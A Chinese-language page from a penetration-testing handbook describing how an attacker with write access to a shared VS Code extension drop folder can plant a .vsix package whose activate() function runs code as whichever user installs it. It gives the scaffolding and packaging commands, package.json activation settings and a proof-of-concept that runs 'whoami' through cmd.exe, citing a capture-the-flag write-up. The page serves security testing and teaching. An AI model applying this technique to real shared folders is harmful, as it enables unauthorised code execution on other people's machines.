# <span class="translation-source-anchor" id="vs-code-extension-drop-share-execution"></span>VS Code 扩展投放共享执行

{{#include ../banners/hacktricks-training.md}}

VS Code 扩展和 Visual Studio VSSDK 扩展都使用 `.vsix` 格式打包，但它们的清单和运行时不同。可写入的 SMB 投放共享**只有在**其他用户或部署作业将其中的包安装到 VS Code 中时，才会成为执行路径。随后，扩展的 `activate()` 函数会在扩展宿主中以该用户的权限运行。仅仅将 `.vsix` 写入共享目录并不会执行它。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="package-and-activation-workflow"></span>打包与激活工作流程

首先确认使用这些包的 VS Code 版本，以及该共享目录是否确实会被同步，或其中的包是否确实会被安装。生成一个 TypeScript 扩展，并将预期的 Node.js 操作放入 `activate()`。使用无需用户选择命令即可运行的激活事件，例如 `onStartupFinished`，然后编译并打包扩展。`engines.vscode` 是**运行时兼容性关卡**；使 `@types/vscode` 与目标 API 版本匹配是一项构建时兼容性措施，而不是安装时要求。<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
npx --package yo --package generator-code -- yo code
npm install --save-dev @types/vscode@^1.118.0
npm install -g @vscode/vsce
vsce package
code --install-extension ./example-0.0.1.vsix   # Test locally before delivery
```

对于运行 VS Code 1.118 的编辑器，相关的 `package.json` 字段如下：<sup>[[1]](#references)[[2]](#references)</sup>

```json
{
  "activationEvents": ["onStartupFinished"],
  "engines": { "vscode": "^1.118.0" },
  "devDependencies": { "@types/vscode": "^1.118.0" }
}
```

一个最小化的 `activate()` 检查可以在扩展宿主中执行命令并记录其输出。只有在确认该扩展包已在预期的账户和会话中激活后，才替换测试操作。`onStartupFinished` 事件在启动完成后触发，因此，在编辑器实际启动、扩展已安装并启用之前，它不能作为代码已执行的证据。<sup>[[1]](#references)[[2]](#references)</sup>

```typescript
import { execFile } from 'node:child_process';
export function activate() {
  execFile('cmd.exe', ['/c', 'whoami'], (_err, stdout) => {
    console.log(stdout);
  });
}
export function deactivate() {}
```

拥有投放共享目录写入权限的攻击者可以上传经过测试的扩展包，然后等待使用该共享目录的作业运行。在 Checkpoint 示例中，恢复的账户拥有的共享目录访问权限提供了这种写入能力；初始使用的低权限账户只能读取该共享目录。请区分这两个前提条件。对于 **Visual Studio** 扩展，请参阅单独的 [Visual Studio VSIX 扩展滥用](visual-studio-vsix-extension-abuse.md)章节，而不要使用此 VS Code 工作流程。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [2] [VS Code - 激活事件](https://code.visualstudio.com/api/references/activation-events)
- [3] [VS Code - 发布扩展](https://code.visualstudio.com/api/working-with-extensions/publishing-extension)
